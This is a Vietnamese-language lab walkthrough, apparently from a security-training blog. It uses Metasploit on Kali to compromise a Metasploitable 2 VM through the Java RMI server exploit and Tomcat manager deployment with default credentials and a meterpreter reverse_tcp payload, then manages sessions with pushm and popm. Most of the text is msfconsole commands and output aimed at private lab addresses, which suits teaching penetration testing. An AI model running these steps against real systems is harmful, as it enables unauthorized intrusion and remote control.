---
title: "LAB C8 - Khai thác lỗ hổng RMI JAVA SERVER"
date: 2021-06-16
category: "LEGAL-HACKING"
excerpt: "Dùng 2 máy: kali và meta2"
draft: false
---Đây là lab nâng cao.

Dùng 2 máy: kali và meta2

            • Msfdb init

      • Msfconsole -q ( -q chế độ yên tĩnh)

      • Show plugin (các plugin lỗi)

      • Show encoders (hiển thị các script mã hóa)

      • Show exploits (nhiều lỗi để khai thác)

      • Ctrl+l (xoá dòn lệnh)

      • Search rmiregistry

      • Use exploit/multi/mic/ java\_rmi\_server

      • Show options

Xác định các lỗ hổng mà dùng câu lệnh

      • Show advanced

      • Show targets

      • Show evasion (khai khác thực tế có thể chạn lại do một số tường lửa từ đó tham khảo để tấn công toàn diện)

      • Show payloads (các payloads tương ứng trong lỗi rmi java)

      • Show options (hiển thị thông số kỹ thuật)

Tiến hành tấn công)

      • set RHORTS 10.0.2.7

      • Options xem lại đã set rhost chưa

      • exploit

      • getuid (xem tên máy)

      • Sysinfo (xem hdh)

      • background (chạy gầm session 1)

      • Dùng lệnh back quay lại

Tìm lỗi khác

      • Search tomcat.

      • Use exploit/multi/http/tomcat\_mgr\_deploy

      • Show options

Tìm payloads tương thích exploit liên quan.

      • set payload java/meterpreter/reverse\_tcp

      • Options (xem đã set chưa)

      • set HttpPassword tomcat

      • set HttpUsername tomcat

      • set target 0

      • set RHOSTS 10.0.2.7

      • set RPORT 8180

      • show options kiểm tra lần cuối Sau đó

      • exploit

Kiểm tra các thống bên máy metas2

            • Metas2 bằng lệnh getuid và sysinfo

Kiểm tra các sessions chạy gầm

Câu lệnh đẩy vào tack

      • Pushm

      • Popm

      • Use exploit/multi/misc/java\_rmi\_server (khai thác lại)

      • bg (backgroud ẩn đi)

\*\*\*Dùng pushm đẩy vào bộ nhớ tạm, popm lấy lại.

\- Msfdb init

\- Msfconsole -q

\- Search rmiregistry

\- msf6 exploit(multi/misc/java\_rmi\_server) > set RHOSTS 10.0.2.5

\- RHOSTS => 10.0.2.5 - msf6 exploit(multi/misc/java\_rmi\_server) > exploit

![](/images/lab-c8-khai-thac-lo-hong-rmi-java-server-image-57.png)

meterpreter > background

\[\*\] Backgrounding session 1...

msf6 exploit(multi/misc/java\_rmi\_server) > back

![](/images/lab-c8-khai-thac-lo-hong-rmi-java-server-image-58.png)

Sau khi khi đã xâm nhập được ta ẩn session đi và back về giao diện msf để tấn công thêm lỗi hỏng khác để mở đường hầm.

msf6 > search tomcat

![](/images/lab-c8-khai-thac-lo-hong-rmi-java-server-image-59.png)

msf6 exploit(multi/http/tomcat\_mgr\_deploy) > set HttpPassword tomcat

HttpPassword => tomcat

msf6 exploit(multi/http/tomcat\_mgr\_deploy) > set HttpPassword tomcat

HttpPassword => tomcat

\- msf6 exploit(multi/misc/java\_rmi\_server) > set RHOSTS 10.0.2.5

\- RHOSTS => 10.0.2.5

\- msf6 exploit(multi/misc/java\_rmi\_server) > exploit

![](/images/lab-c8-khai-thac-lo-hong-rmi-java-server-image-63.png)

Sau khi tấn công đc tomcat session 2 ta trở về bằng lệnh bg và dấu session vào stack bằng lệnh pushm

- meterpreter > bg
- msf6 exploit(multi/http/tomcat\_mgr\_deploy) > pushm

![](/images/lab-c8-khai-thac-lo-hong-rmi-java-server-image-60.png)

Chúng ta tiếp tục load session java

![](/images/lab-c8-khai-thac-lo-hong-rmi-java-server-image-61.png)

Nếu muốn quay về tomcat tức session đang dấu trong stack ta dùng lệnh popm.

msf6 exploit(multi/misc/java\_rmi\_server) > popm

![](/images/lab-c8-khai-thac-lo-hong-rmi-java-server-image-62.png)

Như vậy chúng ta đã dấu các session vào stack và lấy ra một cách dễ dàng.
